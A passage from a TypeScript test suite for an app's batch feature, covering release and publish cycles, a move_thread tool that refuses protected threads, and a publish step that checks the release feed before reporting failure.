      id: 'M-E13', name: 'a far prototype\'s failure first seen by the conditional archive: left in place, no wake, no hold; done once', holder: 'P',
      opts: { then: 'archive-children' },
      run: async (t) => {
        const act = t.remote.act
        t.remote.act = async (...args: Parameters<typeof act>) => {
          if (args[1] !== 'archive') return act(...args)
          t.remote.records[0].failed = true
          return { succeeded: [], failed: [{ sessionId: `${MACID}:x1`, error: 'its last turn failed on its host, so it was not archived' }], away: [] }
        }
        await t.end()
      },
      expect: { runs: ['gate', 'release'], done: 1, told: [['batch thread', 0]], check: (t) => expect(t.remote.records[0].masterId).toBe('m') }
    },
    // R15-S5: the hold comes once the release has saved its `tagging` state (it then waits on the box's version), from
    // each holder that can hold work: a thread here, a current host's hold and confirm, an older host's ask.
    ...(['C', 'L', 'O'] as const).map(
      (h): Cell => ({
        id: `M-C3${h === 'C' ? '' : h.toLowerCase()}`,
        name: 'a hold made while the release waits for the box\'s version (its `tagging` state saved): the first release never starts; the next cycle merges the hold and releases the head with it, once',
        holder: h,
        opts: {
          land: 'all-at-once',
          deployStatus: () => C3.status,
          tip: C3T,
          deps: {
            merge: async (_cwd: string, branch: string) => (C3T.merged.push(branch), (C3T.sha = C3T.held), { sha: C3T.held, merged: true, pushed: true }),
            mergeFromOrigin: async (_cwd: string, branch: string) => (C3T.merged.push(branch), (C3T.sha = C3T.held), { sha: C3T.held, merged: true, pushed: true })
          } as Partial<BatchesDeps>
        },
        run: async (t) => {
          C3T.sha = 'c0ffee0000000000000000000000000000000000'
          C3T.merged = []
          C3.status = new Promise((resolve) => (C3.answer = resolve))
          t.b.landed(t.w.landed('a'))
          void t.b.review('m')
          const tagging = (v: string): boolean => (JSON.parse(v) as { steps: { id: string; detail?: string }[] }).steps.some((x) => x.id === 'release' && x.detail === 'tagging')
          await until(() => t.writes.some(tagging))
          // The release is in its wait for the box's version: the hold now, then the version.
          holdFrom(t, h)
          C3.answer({ phase: 'idle', exit: null, target: null, version: '1.0.1' } as unknown as DeployStatus)
          await until(() => t.done() === 1).catch(() => {})
          await settle()
        },
        expect: {
          runs: ['gate', 'gate', 'release'],
          done: 1,
          check: (t) => {
            expect(C3T.merged).toEqual([h === 'L' ? 'a-follow' : 'far-follow'])
            expect(t.w.runs.at(-1)!.expect).toBe(C3T.held)
          }
        }
      })
    ),
    // R15-S6: the round-14 cuts, each proved on one ordered trace or with distinct outcomes, on every holder.
    ...ALL_HOLDERS.map(
      (h): Cell => ({
        id: `M-B10${SFX[h]}`,
        name: 'land not first (Prepare, Land, Gate, Release), cut after land\'s pass: one ordered trace across the cut, Prepare, Gate and Release each once',
        holder: h,
        opts: { steps: [shell('prepare', 'echo prepare'), S.land, S.gate, S.release] },
        run: async (t) => {
          await t.end()
          await t.bootFrom((r) => step(r, 'land') === 'passed' && step(r, 'prepare') === 'pending')
          // The far holder's boot reads its host before the end goes on: waited for, not timed, so a loaded run reads it too.
          await until(() => t.trace().length >= 3).catch(() => {})
          expect(t.trace()).toEqual(['echo prepare', 'gate', 'release'])
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      })
    ),
    ...ALL_HOLDERS.map(
      (h): Cell => ({
        id: `M-B11${SFX[h]}`,
        name: 'nothing to land, the gate skipped and a command accepted, cut before the release\'s skip: one ordered trace across the cut, the command once, no gate, no release',
        holder: h,
        opts: { research: true, steps: [S.land, S.gate, shell('save', 'echo save'), S.release] },
        run: async (t) => {
          await t.look()
          await t.bootFrom((r) => step(r, 'save') === 'passed' && step(r, 'release') === 'pending')
          expect(t.trace()).toEqual(['echo save'])
        },
        expect: { runs: [], done: 1 }
      })
    ),
    ...ALL_HOLDERS.map(
      (h): Cell => ({
        id: `M-E8${SFX[h]}`,
        name: 'owed, the branch moves and a batch_gate passes while it waits (its thread at work through the wait): the end\'s line stays; done once, no extra automatic gate or release',
        holder: h,
        opts: { tip: E8 },
        run: async (t) => {
          E8.sha = 'c0ffee0000000000000000000000000000000000'
          await t.end(() => t.set({ status: 'running' }))
          // A sibling batch lands: the project branch moves during the owed wait (R14-S7).
          E8.sha = 'c0ffee3333333333333333333333333333333333'
          await t.look()
          expect(t.done()).toBe(0)
          await t.b.gate(t.w.sessions.get('m')!, { release: false })
          await settle()
          t.set({ status: 'idle' })
          await t.look()
        },
        expect: { runs: ['gate', 'release', 'gate'], done: 1, check: (t) => expect(t.w.reports.find((r) => r.text.includes('The batch is done'))!.text).toContain('release-277 tagged') }
      })
    ),
    ...ALL_HOLDERS.map(
      (h): Cell => ({
        id: `M-E14${SFX[h]}`,
        name: 'owed, a batch_gate whose release passed and was saved, cut before its report: told its outcome is not known here, not that nothing ran; the end\'s word once, with its own line (the manual release tagged another)',
        holder: h,
        run: async (t) => {
          await t.end(() => t.set({ status: 'running' }))
          // The manual release tags its own: the report must keep the automatic end's line, not rebuild it from this row.
          t.w.setOutcome((o) => (o.step === 'release' ? { log: 'pushed master at c0ffee0000000000000000000000000000000000 and release-278 to origin\nreleased v278 (tag release-278, package.json 1.0.278)' } : {}))
          await t.b.gate(t.w.sessions.get('m')!)
          await settle()
          // The write where the manual release's pass reached disk, its batch_gate mark still on the row.
          const rows = t.writes.map((v) => JSON.parse(v) as { steps: { id: string; status: string }[]; gateCall?: unknown })
          const began = rows.findIndex((r) => !!r.gateCall && step(r, 'release') === 'running')
          await t.bootFrom((r, i) => i > began && !!(r as { gateCall?: unknown }).gateCall && step(r, 'release') === 'passed')
          t.set({ status: 'idle' })
          await t.look()
        },
        expect: {
          runs: [],
          done: 1,
          failed: [['ended before its report', 1], ['nothing ran', 0]],
          check: (t) => {
            const report = t.w.reports.find((r) => r.text.includes('The batch is done'))!.text
            expect(report).toContain('release-277 tagged')
            expect(report).not.toContain('release-278')
          }
        }
      })
    ),
    ...ROUND15,
    ...ROUND16,
    ...ROUND17,
    ...ROUND18,
    ...ROUND19,
    ...ROUND20,
    ...ROUND21,
    ...ROUND22,
    ...ROUND23,
    ...ROUND24,
    ...ROUND25,
    ...ROUND27,
    ...ROUND29,
    ...ROUND30,
    ...ROUND31,
    ...ROUND33,
    ...ROUND35,
    ...ROUND37,
    ...ROUND39,
    ...ROUND40,
    // F. Done.
    {
      id: 'M-F1', name: 'done, then a thread here lands: a new cycle, a second done report', holder: 'L',
      run: async (t) => { await t.end(); t.b.landed(t.w.landed('h')); await t.look() },
      expect: { runs: ['gate', 'release', 'gate', 'release'], done: 2 }
    }
  ]
  for (const c of CELLS) {
    const test = c.fails ? it.fails : it
    test(`${c.id}: ${c.name}${c.fails ? ` (fails until ${c.fails})` : ''}`, async () => {
      const t = rig(c.holder, c.opts)
      await c.run(t)
      await settle()
      expect(t.runs()).toEqual(c.expect.runs)
      expect(t.done()).toBe(c.expect.done)
      for (const [s, n] of c.expect.told ?? []) expect([s, t.told(s)]).toEqual([s, n])
      for (const [s, n] of c.expect.failed ?? []) expect([s, t.failed(s)]).toEqual([s, n])
      if (c.expect.open !== undefined) expect(t.b.open('m')).toBe(c.expect.open)
      c.expect.check?.(t)
      t.b.dispose()
    })
  }
  // R16-S5: every cell the matrix names is registered here, and no other: a cell built in the wrong place (a spread
  // inside another cell's options) registers nothing, and this says which. The matrix lives in the plan folder of the
  // main checkout; a checkout without it skips the count.
  const matrix = matrixFile()
  const guard = matrix ? it : it.skip
  guard('the cells registered are the cells B-end-matrix.md names (R16-S5)', () => {
    const named = new Set<string>()
    for (const line of readFileSync(matrix!, 'utf8').split('\n')) {
      if (!line.startsWith('|')) continue
      // The Test column: ids of this table, apart from those another file's test holds.
      const test = line.split('|').slice(1, -1).at(-1) ?? ''
      for (const part of test.split(';')) if (!/\.test\.ts/.test(part)) for (const id of part.match(/\bM-[A-Z]+\d+[a-z]*\b/g) ?? []) named.add(id)
    }
    const registered = new Set(CELLS.map((c) => c.id))
    expect(CELLS.length).toBe(registered.size)
    expect({ unregistered: [...named].filter((id) => !registered.has(id)).sort(), unnamed: [...registered].filter((id) => !named.has(id)).sort() }).toEqual({ unregistered: [], unnamed: [] })
  })
})

/** The plan folder's matrix: this checkout's, or, from a worktree, the main checkout's (its .git file names it). */
function matrixFile(): string | null {
  const rel = join('.temp-code', 'plans', 'docket-philosophy', 'r1', 'B-end-matrix.md')
  const here = join(process.cwd(), rel)
  if (existsSync(here)) return here
  try {
    const gitdir = /^gitdir: (.+)$/m.exec(readFileSync(join(process.cwd(), '.git'), 'utf8'))?.[1]
    if (!gitdir) return null
    const main = join(gitdir.trim(), '..', '..', '..', rel)
    return existsSync(main) ? main : null
  } catch {
    return null
  }
}

/** The jobs this host has a stand-in of, and the code workspace its projects are in. */
const jobs = (w: ReturnType<typeof world>, ...list: { id: string; sector: string }[]): void => {
  setLinkSource({ host: 'local', rows: () => [] })
  ;(w.registry as { listWorkspaces?: () => unknown[] }).listWorkspaces = () => [...list.map((j) => ({ ...j, name: j.id, path: `/work/${j.id}`, kind: 'work', home: 'env_home' })), { id: 'w1', name: 'code', path: '/repo' }]
}

describe('Batches: move_thread (lane N5)', () => {
  afterEach(() => setLinkSource({ host: '', rows: () => [] }))
  const PC = `env_${'p'.repeat(22)}`
  it('refuses protected adoptions and refuses to move members of a saved batch', async () => {
    const link = { by: 'thread' as const, host: 'local', workspaceId: 'job' }
    const members = [
      meta('project', { linkFrom: { ...link, projectSector: 'purdue' } }),
      meta('marked', { linkFrom: link }),
      meta('recipient', { projectPress: true }),
      meta('remote-start', { farStarter: 'project' })
    ]
    const w = world({ children: [meta('m'), ...members] })
    const move = vi.fn()
    const b = w.make({ move })
    for (const member of members) {
      expect(await b.adoptTool(w.sessions.get('m')!, { threadId: member.id })).toMatch(/^refused: a job's thread started it, or its sends wait for his press, so this master cannot take it/)
      expect(w.sessions.get(member.id)?.masterId).toBeFalsy()
      // A batch saved before this check may still contain the member.
      w.sessions.set(member.id, { ...member, masterId: 'm' })
      expect(await b.moveTool(w.sessions.get('m')!, { threadId: member.id, to: PC })).toMatch(/only he can move it, from a window/)
    }
    expect(move).not.toHaveBeenCalled()
  })

  it("moves a job's thread for a job's master he started, and says so on the wire", async () => {
    const link = { by: 'thread' as const, host: 'local', workspaceId: 'job', projectSector: 'cosmic' }
    const w = world({ children: [meta('m', { linkFrom: link }), meta('a', { masterId: 'm', title: 'Cart fix', linkFrom: link })] })
    jobs(w, { id: 'job', sector: 'cosmic' })
    let takes = false
    const move = vi.fn(async (p: { sessionId: string; to: string }) => ({ sessionId: p.sessionId, to: p.to }))
    const b = w.make({ environmentId: 'env_here', move, remote: { ...fakeRemote([]), offers: () => takes, adopt: async (_m, ids) => ({ adopted: [...ids], refused: [] }) } })
    // An older computer could not check its job at the adoption: the thread stays.
    expect(await b.moveTool(w.sessions.get('m')!, { threadId: 'a', to: PC })).toMatch(/^refused: "Cart fix" stays where it is: .* older Docket/)
    expect(move).not.toHaveBeenCalled()
    takes = true
    expect(await b.moveTool(w.sessions.get('m')!, { threadId: 'a', to: PC })).toBe(`Moved "Cart fix" to ${PC}; it is ${PC}:a in your batch now.`)
    expect(move).toHaveBeenCalledWith({ sessionId: 'a', from: 'env_here', to: PC, byTool: 'job' })
    // The app's own move for load takes no job's thread with it.
    w.set('a', { masterId: 'm' })
    expect(await b.moveForLoad('m', 'a', PC, '/wt')).toEqual({ moved: null, words: "refused: a job's thread started it, or its sends wait for his press, so only he can move it, from a window" })
    expect(move).toHaveBeenCalledTimes(1)
  })

  it('moves nothing the batch could not take back there: a withheld job\'s, a Work Chat, a thread of another job', async () => {
    const link = (workspaceId: string, projectSector: string) => ({ by: 'thread' as const, host: 'local', workspaceId, projectSector })
    const move = vi.fn()
    const ask = async (master: Partial<SessionMeta>, child: Partial<SessionMeta>): Promise<string> => {
      const w = world({ children: [meta('m', master), meta('a', { masterId: 'm', title: 'Cart fix', ...child })] })
      jobs(w, { id: 'uni', sector: 'purdue' }, { id: 'job', sector: 'cosmic' })
      return w.make({ environmentId: 'env_here', move }).moveTool(w.sessions.get('m')!, { threadId: 'a', to: PC })
    }
    expect(await ask({ linkFrom: link('uni', 'purdue') }, { linkFrom: link('uni', 'purdue') })).toMatch(/^refused: "Cart fix" stays where it is: the threads of this job stay on their computer/)
    expect(await ask({ scope: 'work', projectId: null }, { scope: 'work', projectId: null })).toMatch(/^refused: "Cart fix" stays where it is: a thread in no job/)
    expect(await ask({ linkFrom: link('job', 'cosmic') }, { linkFrom: link('uni', 'purdue') })).toMatch(/is not a thread of your job/)
    expect(move).not.toHaveBeenCalled()
  })

  it('moves a thread of the batch at rest and adopts it where it landed; a far one\'s old record goes; refuses one at work, one of no batch, and a move that failed', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', title: 'Cart fix' }), meta('busy', { masterId: 'm', status: 'running', title: 'Busy' }), meta('loose')] })
    const remote = { ...fakeRemote([far('x1', { status: 'idle' })]), movedAway: (masterId: string, envId: string, sessionId: string) => gone.push([masterId, envId, sessionId]) }
    const gone: string[][] = []
    const moves: { sessionId: string; from: string; to: string }[] = []
    let fail: string | null = null
    const b = w.make({
      environmentId: 'env_here',
      remote: { ...remote, adopt: async (_m, ids) => ({ adopted: [...ids], refused: [] }) },
      move: async (p) => {
        moves.push(p)
        if (fail) throw new Error(fail)
        // It lands on that host; here when this host is the one named.
        if (p.to === 'env_here') w.sessions.set(p.sessionId, meta(p.sessionId, { title: 'Far x1' }))
        return { sessionId: p.sessionId, to: p.to }
      }
    })
    const master = w.sessions.get('m')!
    expect(await b.moveTool(master, { threadId: 'a', to: PC })).toBe(`Moved "Cart fix" to ${PC}; it is ${PC}:a in your batch now.`)
    expect(moves).toEqual([{ sessionId: 'a', from: 'env_here', to: PC, byTool: true }])
    // A far one moves from its host, and its record there goes.
    expect(await b.moveTool(master, { threadId: `${MACID}:x1`, to: PC })).toMatch(/^Moved "Far x1"/)
    expect(moves.at(-1)).toEqual({ sessionId: 'x1', from: MACID, to: PC, byTool: true })
    expect(gone).toEqual([['m', MACID, 'x1']])
    // Back to this host: adopted here by its own id.
    expect(await b.moveTool(master, { threadId: `${MACID}:x1`, to: 'env_here' })).toMatch(/it is x1 in your batch now/)
    expect(await b.moveTool(master, { threadId: 'busy', to: PC })).toBe('refused: "Busy" is running; a thread moves only at rest')
    expect(await b.moveTool(master, { threadId: 'loose', to: PC })).toBe('refused: loose (not in your batch)')
    expect(await b.moveTool(master, { threadId: 'a', to: 'env_here' })).toBe('refused: "Cart fix" is already on that computer')
    fail = 'forbidden: a managed computer neither gives nor takes threads'
    expect(await b.moveTool(master, { threadId: 'a', to: PC })).toBe('refused: "Cart fix" stays where it is (forbidden: a managed computer neither gives nor takes threads)')
    expect(await b.moveTool(w.sessions.get('loose')!, { threadId: 'a', to: PC })).toMatch(/^refused: move_thread is for a master thread/)
  })

  it("the app's own move for load is the same move with the same checks: at rest only, a member only, a live master only", async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', title: 'Cart fix' }), meta('busy', { masterId: 'm', status: 'running', title: 'Busy' }), meta('loose')] })
    const WT = '/srv/work/docket/.claude/worktrees/cart-fix'
    const moves: { sessionId: string; from: string; to: string }[] = []
    let fail: string | null = null
    const b = w.make({
      environmentId: 'env_here',
      remote: { ...fakeRemote([]), adopt: async (_m, ids) => ({ adopted: [...ids], refused: [] }) },
      move: async (p) => {
        moves.push(p)
        if (fail) throw new Error(fail)
        return { sessionId: p.sessionId, to: p.to }
      }
    })
    // No tool call stands behind it, and its answer names the thread's new id in the batch.
    expect(await b.moveForLoad('m', 'a', PC, WT)).toEqual({ moved: `${PC}:a`, words: `Moved "Cart fix" to ${PC}; it is ${PC}:a in your batch now.` })
    // The move is told which folder to carry: the thread's own worktree.
    expect(moves).toEqual([{ sessionId: 'a', from: 'env_here', to: PC, byTool: true, cwd: WT }])
    expect(await b.moveForLoad('m', 'busy', PC, WT)).toEqual({ moved: null, words: 'refused: "Busy" is running; a thread moves only at rest' })
    expect(await b.moveForLoad('m', 'loose', PC, WT)).toEqual({ moved: null, words: 'refused: loose (not in your batch)' })
    // A thread that is no master, or a master that is gone, moves nothing.
    expect(await b.moveForLoad('loose', 'a', PC, WT)).toEqual({ moved: null, words: 'refused: its master is gone' })
    expect(await b.moveForLoad('nobody', 'a', PC, WT)).toEqual({ moved: null, words: 'refused: its master is gone' })
    // The far computer's own refusal of the move is kept as the answer: nothing moved.
    fail = 'forbidden: a managed computer neither gives nor takes threads'
    expect((await b.moveForLoad('m', 'a', PC, WT)).moved).toBeNull()
    expect(moves).toHaveLength(2)
    // Landed there but not taken back into the batch: said apart, with its new id, never as "it stays".
    fail = null
    const lost = w.make({
      environmentId: 'env_here',
      remote: { ...fakeRemote([]), adopt: async (_m, ids) => ({ adopted: [], refused: ids.map((sessionId) => ({ sessionId, why: 'its computer did not answer' })) }) },
      move: async (p) => ({ sessionId: p.sessionId, to: p.to })
    })
    expect(await lost.moveForLoad('m', 'a', PC, WT)).toMatchObject({ moved: `${PC}:a`, adopted: false })
  })
})

describe('Batches: a publish that checks before it says failed', () => {
  const quick = { publishPollMs: 5, feedRereadMs: 1 }
  /** A batch of master m whose end runs land, gate, release and publish. */
  const ending = (extra: Partial<BatchesDeps> = {}) => {
    const w = world()
    const b = w.make({ ...quick, ...extra })
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.publish] })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    return { w, b, review: () => b.review('m') }
  }

  it('passes at once, asking no Mac, when the release is already live', async () => {
    const feed = fakeFeed()
    feed.live('1.0.277')
    const { w, b, review } = ending({ releaseState: feed.releaseState })
    await review()
    expect(w.publish.calls).toEqual([])
    expect(steps(b.get('m')).publish).toEqual(['passed', 'v1.0.277 is live, Mac and Windows'])
    expect(b.get('m').steps[3].log).toContain('== v1.0.277 was already live when the publish was asked for: Mac files live, Windows files live; the feed serves v1.0.277')
    expect(w.announced).toEqual(['1.0.277'])
  })

  it('reads the feed before it says failed: a Mac that failed after the release went out passed', async () => {
    const feed = fakeFeed()
    const { w, b, review } = ending({ releaseState: feed.releaseState })
    const run = review()
    await until(() => w.publish.calls.length === 1)
    feed.live('1.0.277', 'live')
    w.publish.finish({ ok: false, exit: 1, version: '1.0.277', text: 'the feed still serves 1.0.276' })
    await run
    expect(steps(b.get('m')).publish).toEqual(['passed', 'v1.0.277 is live, Mac and Windows'])
    expect(b.get('m').steps[3].log.at(-1)).toBe("== The Mac's publish of v1.0.277 FAILED (exit 1): the feed still serves 1.0.276 But the release is out: Mac files live, Windows files live; the feed serves v1.0.277")
    expect(w.reports.filter((r) => r.status === 'failed')).toEqual([])
  })

  it('reads the feed twice (a minute apart outside tests) before a failure stands, and says what it found', async () => {
    const feed = fakeFeed()
    const { w, b, review } = ending({ releaseState: feed.releaseState })
    const run = review()
    await until(() => w.publish.calls.length === 1)
    const before = feed.reads.length
    w.publish.finish({ ok: false, exit: 1, version: '1.0.277', text: 'notarization failed' })
    await run
    expect(feed.reads.length - before).toBe(2)
    expect(steps(b.get('m')).publish[0]).toBe('failed')
    expect(w.reports.at(-1)).toMatchObject({ status: 'failed', text: expect.stringContaining('The feed was read before this was called failed: Mac files not there, Windows files not there; the feed serves v1.0.276.') })
  })

  it('a publish whose own process died with the host passed when the feed serves it', async () => {
    const feed = fakeFeed()
    feed.live('1.0.9', 'live')
    const w = world()
    w.store.setSetting(
      'batch:m',
      JSON.stringify({ masterId: 'm', rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release, S.publish], then: 'notify' }, version: '1.0.9', released: 'c0ffee0000000000000000000000000000000000', steps: [{ id: 'publish', status: 'running', detail: 'v1.0.9 on the Mac', at: 1, log: [] }], landed: ['a'] })
    )
    const b = w.make({ ...quick, releaseState: feed.releaseState })
    await b.resumeAfterBoot()
    await until(() => steps(b.get('m')).publish[0] !== 'running')
    expect(steps(b.get('m')).publish).toEqual(['passed', 'v1.0.9 is live, Mac and Windows'])
    expect(w.reports.at(-1)).toMatchObject({ status: 'done', text: expect.stringContaining("The batch's publish of v1.0.9 went out: this host restarted while it ran") })
    expect(w.publish.calls).toEqual([])

    // Not out: failed as before, with what the feed serves.
    const w2 = world()
    w2.store.setSetting(
      'batch:m',
      JSON.stringify({ masterId: 'm', rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release, S.publish], then: 'notify' }, version: '1.0.9', steps: [{ id: 'publish', status: 'running', detail: 'v1.0.9 on the Mac', at: 1, log: [] }], landed: ['a'] })
    )
    const late = fakeFeed({ feed: '1.0.8' })
    const b2 = w2.make({ ...quick, releaseState: late.releaseState })
    await b2.resumeAfterBoot()
    // Not out yet: the Mac's run may go on, so the feed is read each minute to the publish's deadline.
    await until(() => /reading the feed each minute/.test(steps(b2.get('m')).publish[1] as string))
    expect(steps(b2.get('m')).publish).toEqual(['running', 'this host restarted during the publish; reading the feed each minute, 90 min left'])
    w2.tick(91 * 60_000)
    await until(() => steps(b2.get('m')).publish[0] !== 'running')
    expect(steps(b2.get('m')).publish).toEqual(['failed', 'the host restarted during the publish; its outcome is on the Mac'])
    expect(w2.reports.at(-1)).toMatchObject({ status: 'failed', text: expect.stringContaining("v1.0.9 is not out by the publish's deadline (Mac files not there") })

    // Out a few minutes after the restart: passed.
    const w3 = world()
    w3.store.setSetting(
      'batch:m',
      JSON.stringify({ masterId: 'm', rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release, S.publish], then: 'notify' }, version: '1.0.9', steps: [{ id: 'publish', status: 'running', detail: 'v1.0.9 on the Mac', at: 1, log: [] }], landed: ['a'] })
    )
    const soon = fakeFeed({ feed: '1.0.8' })
    let reads = 0
    const b3 = w3.make({ ...quick, releaseState: async (v: string) => (++reads === 4 && soon.live('1.0.9'), soon.releaseState(v)) })
    await b3.resumeAfterBoot()
    await until(() => steps(b3.get('m')).publish[0] !== 'running')
    expect(steps(b3.get('m')).publish[0]).toBe('passed')
  })

  it('waits for the Mac that can publish, under one line that names it, and starts by itself when it is back', async () => {
    const feed = fakeFeed()
    const { w, b, review } = ending({ releaseState: feed.releaseState })
    w.publish.waitFor('MacBook Pro', 'it is not linked')
    const run = review()
    await until(() => steps(b.get('m')).publish[0] === 'running')
    expect(steps(b.get('m')).publish).toEqual(['running', 'waiting for MacBook Pro: it is not linked'])
    const since = b.get('m').steps[3].startedAt
    expect(w.publish.calls).toEqual([])
    expect(w.reports.filter((r) => r.status === 'failed')).toEqual([])
    // Still waiting a while later: nothing failed, nothing asked.
    await new Promise((r) => setTimeout(r, 30))
    expect(steps(b.get('m')).publish[1]).toBe('waiting for MacBook Pro: it is not linked')
    w.publish.macBack()
    await until(() => w.publish.calls.length === 1)
    expect(steps(b.get('m')).publish).toEqual(['running', 'v1.0.277 on the Mac'])
    // One step from the wait's start: its time counts the wait too, and its log keeps the wait's lines.
    expect(b.get('m').steps[3].startedAt).toBe(since)
    expect(b.get('m').steps[3].log).toContain('== the Mac can publish again: starting v1.0.277')
    feed.live('1.0.277')
    w.publish.line('phase ✓ total 4m12s 1.0.277')
    // The Mac half is live: announced at once. The step ends when the Mac's Windows pass has said how it went.
    await until(() => w.announced.includes('1.0.277'))
    expect(steps(b.get('m')).publish).toEqual(['running', 'v1.0.277 is live for the Mac; its Windows files next'])
    w.publish.line('phase ✓ windows 4m02s')
    await run
    expect(steps(b.get('m')).publish).toEqual(['passed', expect.stringMatching(/^v1\.0\.277 published in \d+s; Windows files live$/)])
  })

  it('a wait can be stopped, and says what it waited for', async () => {
    const { w, b, review } = ending({ releaseState: fakeFeed().releaseState })
    w.publish.waitFor('MacBook Pro', 'it is not linked')
    const run = review()
    await until(() => steps(b.get('m')).publish[0] === 'running')
    expect(await b.stopStep('m', 'publish')).toEqual({ stopped: true })
    await run
    expect(steps(b.get('m')).publish).toEqual(['failed', 'The publish of v1.0.277 was stopped while it waited for MacBook Pro.'])
  })

  it('a Mac that drops mid-publish is asked nothing more: its run is followed on the feed, and it passes when the release goes out', async () => {
    const feed = fakeFeed()
    let reads = 0
    const releaseState = async (version: string) => {
      // Live at "minute 6": the sixth read after the drop.
      if (++reads === 8) feed.live('1.0.277')
      return feed.releaseState(version)
    }
    const { w, b, review } = ending({ releaseState })
    const run = review()
    await until(() => w.publish.calls.length === 1)
    w.publish.fail(new MacWentOffline())
    await until(() => /reading the feed each minute/.test(steps(b.get('m')).publish[1] as string))
    expect(steps(b.get('m')).publish).toEqual(['running', "the Mac's run goes on; reading the feed each minute, 90 min left"])
    await run
    // One ask only, and the release out is a pass.
    expect(w.publish.calls).toHaveLength(1)
    expect(steps(b.get('m')).publish[0]).toBe('passed')
    expect(b.get('m').steps[3].log).toContain("== The Mac's publish (env_mac) failed: the Mac went offline during the publish: the Mac is asked nothing more; its own run may still make v1.0.277, so the feed is read each minute until the publish's deadline")
    expect(w.reports.filter((r) => r.status === 'failed')).toEqual([])
  })

  it('a Mac that answers "a publish is already running" is not asked again either, and the step follows the feed', async () => {
    const feed = fakeFeed()
    let reads = 0
    const releaseState = async (version: string) => {
      if (++reads === 4) feed.live('1.0.277')
      return feed.releaseState(version)
    }
    const { w, b, review } = ending({ releaseState })
    const run = review()
    await until(() => w.publish.calls.length === 1)
    w.publish.finish({ ok: false, exit: 1, version: '1.0.277', text: 'a publish of v1.0.277 is already running' })
    await run
    expect(w.publish.calls).toHaveLength(1)
    expect(steps(b.get('m')).publish[0]).toBe('passed')
  })

  it('a Mac busy with an earlier version is asked again, the same Mac, when that ends; one busy with a later version stands this step down', async () => {
    const feed = fakeFeed()
    const { w, b, review } = ending({ releaseState: feed.releaseState })
    const run = review()
    await until(() => w.publish.calls.length === 1)
    w.publish.finish({ ok: false, exit: 1, version: '1.0.277', text: 'a publish of v1.0.276 is already running' })
    await until(() => w.publish.calls.length === 2)
    expect(b.get('m').steps[3].log).toContain('== the Mac is publishing v1.0.276: v1.0.277 is asked of it again when that ends')
    feed.live('1.0.277')
    w.publish.line('phase ✓ total 4m12s 1.0.277')
    w.publish.line('phase ✓ windows 4m02s')
    await run
    expect(steps(b.get('m')).publish[0]).toBe('passed')

    const later = ending({ releaseState: fakeFeed().releaseState })
    const run2 = later.review()
    await until(() => later.w.publish.calls.length === 1)
    later.w.publish.finish({ ok: false, exit: 1, version: '1.0.277', text: 'a publish of v1.0.278 is already running' })
    await run2
    expect(later.w.publish.calls).toHaveLength(1)
    expect(steps(later.b.get('m')).publish).toEqual(['skipped', 'not published: the Mac is publishing v1.0.278, a later release that holds everything v1.0.277 has'])
  })

  it("a followed run fails only at the publish's own deadline, saying what the feed serves", async () => {
    const feed = fakeFeed()
    const { w, b, review } = ending({ releaseState: feed.releaseState })
    const run = review()
    await until(() => w.publish.calls.length === 1)
    w.publish.fail(new MacWentOffline())
    await until(() => /reading the feed each minute/.test(steps(b.get('m')).publish[1] as string))
    w.tick(91 * 60_000)
    await run
    expect(steps(b.get('m')).publish[0]).toBe('failed')
    expect(w.reports.at(-1)).toMatchObject({ status: 'failed', text: expect.stringContaining("Its run was followed on the feed until the publish's deadline, and v1.0.277 is not out: Mac files not there") })
    expect(w.publish.calls).toHaveLength(1)
  })

  it('does not publish an older release over a later one, and says why', async () => {
    const feed = fakeFeed({ feed: '1.0.278', mac: 'absent' })
    const { w, b, review } = ending({ releaseState: feed.releaseState })
    await review()
    expect(w.publish.calls).toEqual([])
    expect(steps(b.get('m')).publish).toEqual(['skipped', 'not published: v1.0.278, a later release, is live and holds everything v1.0.277 has; publishing the older one now would take Latest from it'])
    expect(w.reports.filter((r) => r.status === 'failed')).toEqual([])
  })

  it('two masters publishing one version at once: the second joins the first and reports its result', async () => {
    const feed = fakeFeed()
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', createdAt: 2 }), meta('n'), meta('c', { masterId: 'n', createdAt: 3 })] })
    w.set('n', { isMaster: true })
    w.registry.hasCompletedTurn = () => true
    const b = w.make({ ...quick, releaseState: feed.releaseState })
    for (const [m, child] of [['m', 'a'], ['n', 'c']]) {
      b.setRules(m, { steps: [S.land, S.gate, S.release, S.publish] })
      b.landed(w.landed(child))
    }
    const first = b.review('m')
    await until(() => w.publish.calls.length === 1)
    const second = b.review('n')
    await until(() => steps(b.get('n')).publish[0] === 'running')
    expect(steps(b.get('n')).publish).toEqual(['running', 'v1.0.277, with the publish "T m" started'])
    feed.live('1.0.277')
    w.publish.line('phase ✓ total 4m12s 1.0.277')
    w.publish.line('phase ✓ windows 4m02s')
    await first
    await second
    expect(w.publish.calls).toHaveLength(1)
    expect(steps(b.get('m')).publish[0]).toBe('passed')
    expect(steps(b.get('n')).publish).toEqual(['passed', `${steps(b.get('m')).publish[1]}, by the publish "T m" started`])
  })

  it("gives the Mac's own Windows pass its time when its run was not seen to end, and builds nothing when that pass gets there", async () => {
    const feed = fakeFeed()
    // Live for the Mac before any Mac is asked: whoever published it may still be in its Windows pass.
    feed.live('1.0.277', 'absent')
    const builds: string[] = []
    const windowsHalf = { build: (job: { version: string }) => (builds.push(job.version), { done: Promise.resolve({ ok: true, text: 'done' }), stop: () => {} }) }
    const { b, review } = ending({ releaseState: feed.releaseState, windowsHalf, winGraceMs: 80 })
    const run = review()
    await until(() => b.get('m').steps[3].log.some((l) => l.includes("the Mac's own Windows pass is given until")))
    // The step runs on while it waits: nothing after it starts under the Windows files.
    expect(steps(b.get('m')).publish).toEqual(['running', 'v1.0.277 is live for the Mac; its Windows files next'])
    // The Mac's pass adds the files while the grace runs; after it, the release is read again.
    feed.set({ windows: 'live' })
    await run
    expect(b.get('m').steps[3].log).toContain('== v1.0.277: Mac half live, Windows half live')
    expect(steps(b.get('m')).publish).toEqual(['passed', 'v1.0.277 is live for the Mac; Windows files live'])
    expect(builds).toEqual([])
  })

  it('an older version waiting for its Mac ends when a newer one is in line, and the newer one publishes', async () => {
    const feed = fakeFeed()
